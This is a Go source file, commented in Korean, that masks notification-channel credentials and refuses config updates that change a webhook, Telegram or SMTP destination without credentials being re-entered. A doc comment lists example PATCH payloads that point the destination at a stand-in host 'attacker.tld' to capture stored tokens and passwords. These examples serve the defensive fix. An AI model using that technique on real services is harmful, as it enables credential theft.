package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix는 마스킹 값의 표시 접두다. API가 자격 증명을 돌려줄 때 이 접두 값으로 실제 내용을
// 대체하고, 갱신 API는 접두 값을 받으면 「DB 원래 값 유지」로 이해한다.
//
// 빈 문자열이나 고정 상수가 아닌 접두를 쓰는 것은 식별 가능한 정보를 조금 담기 위해서다
// (MaskedValue 참조). 사용자가 키를 다시 붙여 넣지 않고 「어느 봇인지」 구분할 수 있게 한다.
const MaskedPrefix = "__masked__"

// MaskedValue는 마스킹 값을 만든다:
//
//	"__masked__"              원값이 너무 짧아 힌트 없음
//	"__masked__:…ab12cd"      원값의 끝 6자를 식별 힌트로
//
// 끝 6자만 드러내는 것은 의도적이다: Webhook 주소의 식별 정보는 마지막 구간(discord의 key,
// teams의 봇 id)에 있고 앞부분은 봇마다 같아 식별 가치가 없다. 끝 6자로는 자격 증명을 복원할 수 없지만
// 설정자가 「내 그 그룹」임을 알아보기에는 충분하다.
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked는 값이 마스킹 값인지(API 응답 후 수정 안 함) 알려준다.
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig는 설정 사본을 반환하며 그 채널의 자격 증명 필드를 마스킹 값으로 바꾼다.
//
// 모르는 채널 유형이면 원래 설정이 아니라 빈 map을 반환한다 — UI가 「설정 사용 불가」를 보이는 편이,
// 유형을 못 알아볼 때 자격 증명이 있을 수 있는 원본 전체를 돌려주는 것보다 낫다.
// 자격 증명이 아닌 필드는 그대로 두어 UI가 정상 표시되게 한다.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// headers 같은 중첩 구조는 자격 증명 하나로 통째 처리한다: 하위 키를 하나씩 판단하려면 채널마다
		// 「어느 하위 키가 자격 증명인지」 규칙을 또 선언해야 해 복잡도가 이득보다 훨씬 크다.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials는 「대상 주소가 바뀌었는데 호출 측이 자격 증명 필드에 대해
// 명시하지 않았다」를 뜻한다. 조용히 허용하거나 조용히 자격 증명을 버리지 않고 이를 반환하는 이유는
// PrepareConfigUpdate 참조.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // 바뀐 목적지 키
	Missing []string // 명시하지 않은 자격 증명 키
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "대상 주소(" + strings.Join(e.Changed, "、") + ")가 변경되었습니다. 자격 증명 필드(" +
		strings.Join(e.Missing, "、") + ")도 다시 입력하세요: 새 값을 넣거나, 명시적으로 비워 더 이상 자격 증명이 필요 없음을 나타내세요." +
		"기존 자격 증명은 이전 주소에만 유효하며, 그대로 쓰면 새 주소에 넘기는 것과 같습니다."
}

// PrepareConfigUpdate는 채널 설정을 병합하면서 「대상 주소 변경」이라는 보안 민감 상황을 처리한다.
//
// 채널 갱신 경로에서 맨 MergeConfig 대신 쓰며, 실측 가능한 다음 경로를 해결한다:
// 대상 주소(어디로 보낼지)와 자격 증명(어떤 신원으로 보낼지)은 독립 필드인데, MergeConfig는
// 「언급 안 한 키」를 모두 DB 원래 값으로 유지한다. 그래서 채널을 PATCH할 수 있는 사람이
// **주소만 바꾸고 자격 증명은 언급하지 않으면** 서버가 DB의 실제 자격 증명을 그가 통제하는
// 엔드포인트로 보내게 만들 수 있다:
//
//	webhook  {config:{url:"https://attacker.tld"}}  → 원래 Authorization 헤더가 요청과 함께 나감
//	telegram {config:{base_url:"https://attacker.tld"}} → /bot<진짜Token>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    → STARTTLS 후 사용자 이름과 비밀번호를 넘김
//
// 이 경로는 완전히 조용하고 리다이렉트에 의존하지 않아(그래서 호스트 간 이동 거부로는 못 막음),
// 이 패키지의 마스킹 장치의 목표 — 「자격 증명을 브라우저에 돌려주지 않는다」 — 를 바로 뚫는다.
//
// 규칙: 목적지 키가 새 값으로 바뀌면 호출 측은 **모든** 자격 증명 키에 대해 명시해야 한다:
//   - 새 값 제공 → 새 값 사용
//   - 빈 문자열을 명시 → 이 필드는 더 이상 자격 증명이 필요 없음(비우기 의미 유지)
//   - 마스킹 값을 그대로 되보냄 / 키를 아예 언급 안 함 → 거부
//
// 셋째도 거부하는 이유는 「마스킹 값」의 의미가 바로 「옛 자격 증명 유지」인데 옛 자격 증명은
// 옛 주소에만 유효하기 때문이다. 일부러 「자격 증명 자동 폐기」를 하지 않는다 — 선택 자격 증명 필드
// (webhook의 headers, email의 password)에서는 「인증이 사라졌는데 API는 200」이 조용히 되어
// 오류보다 찾기 어렵다. 운영자가 한 번 더 입력하는 편이 낫다.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("채널 유형 %q이(가) 등록되지 않았습니다", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// 문자열이 아닌 자격 증명 값(webhook의 headers가 객체인 경우 등) 안에 마스킹 리터럴이 박혀 있으면,
	// 호출 측이 「원래 값 유지」 센티널을 구조체 내부에 넣은 것이다. MergeConfig는 「접두가 있는 문자열」만
	// 마스킹으로 인정해, 이런 형태는 일반 객체로 그대로 저장된다 — DB에 리터럴 "__masked__"가 실제로
	// 저장되어 이후 인증이 아무 오류 없이 조용히 무효가 된다. 거부하는 편이 낫다.
	//
	// 이 검사는 **맨 앞**에 둬야 한다: 주소가 안 바뀌면 조기 반환하므로 뒤에 두면 「주소 변경」 경로만
	// 덮는다(첫 버전이 바로 이렇게 잘못 두었고 테스트가 잡았다).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// 실제로 바뀐 목적지 키를 찾는다. 마스킹 값은 「안 바뀜」.
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// 주소가 안 바뀌면 일반 병합(마스킹 값은 원래 값 유지, 빈 문자열은 비움, 나머지는 덮어씀).
		return MergeConfig(stored, incoming), nil
	}

	// 주소가 바뀜: 모든 자격 증명 키에 대해 명시를 요구.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers는 마스킹 센티널을 문자열이 아닌 구조 안에 넣어 제출하는 것을 거부한다.
//
// 마스킹 장치의 전제는 「값 전체가 문자열」이다. webhook의 headers 같은 객체 필드는 통째 마스킹
// (문자열 "__masked__")하거나 통째 제출만 가능하다. 객체 안에 센티널을 넣으면 「그대로 유지」를
// 표현하지도 못하고 실제 값으로 DB에 저장된다.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("필드 %s의 내용에 마스크 표시 %q이(가) 있습니다: 이 필드는 전체를 비워 사용 유지를 나타내거나 전체를 새 값으로 제출해야 하며, 구조체 내부에 마스크 자리표시자를 끼워 넣을 수 없습니다",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue는 두 설정 값이 같은지 비교한다. JSON 직렬화로 비교하는 것은 타입 차이를 함께
// 처리하기 위해서다 — 프런트엔드가 보낸 포트는 number인데 DB에서 읽으면 float64라 == 로는 오판한다.
//
// 「빈 값」은 먼저 정규화해 비교해야 한다: 빈 문자열과 「키 없음」은 이 설정 모델에서 같은 상태다.
// MergeConfig가 빈 문자열을 명시적 비우기로 보고 키를 delete하기 때문이다. 정규화하지 않으면 항상
// 비워 두는 선택 목적지 필드(Telegram의 base_url이 유일: 비면 공식 주소)가 이 경로를 탄다 —
//
//	생성 때 base_url:"" 저장  →  첫 저장에서 MergeConfig가 키 삭제
//	→ 두 번째 저장 때 incoming은 "", stored는 키 없음이라 「주소 변경」으로 판정
//	→ 자격 증명이 마스킹 값 → 400 「대상 주소가 바뀌었으니 자격 증명 필드를 다시 입력하세요」
//
// 이후 저장이 매번 실패하며, 사용자가 Bot Token을 다시 붙여 넣기 전까지는 아무것도 안 바꿨는데도 그렇다.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue는 설정 값이 「빈 값」인지 판정한다.
// 기준은 MergeConfig의 비우기 판정(strings.TrimSpace(s) == "")과 같아야 한다.
// 아니면 「MergeConfig는 삭제, sameConfigValue는 값 있음」의 틈이 생긴다.
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig는 incoming을 stored 위에 병합해 채널 설정을 갱신한다.
//
// 규칙:
//   - incoming 값이 마스킹인 키 → stored 원래 값 유지(사용자가 안 바꿈)
//   - incoming 값이 빈 문자열인 키 → 명시적 비우기로 보고 키 삭제
//   - 나머지 키 → incoming 값으로 덮어씀
//   - stored에만 있는 키 → 유지(부분 갱신 의미)
//
// 빈 문자열이 「비우기」인지는 분명해야 한다: 프런트엔드 폼은 안 채운 필드를 빈 문자열로 보내는데,
// 유효 값으로 쓰면 「비워 두면 원래 값 유지」 필드가 실제로 지워진다. 여기서는 명시적 비우기를
// 택한다. 잘못 설정한 필드를 지우려 할 때 사용자에게 다른 표현 수단이 없기 때문이다
// (필드를 빼면 「미제공」과 「빈 값 제공」을 구분할 수 있지만 UI는 그 차이를 쓰지 않는다).
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // 마스킹 값 = 수정 안 함, stored 유지
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
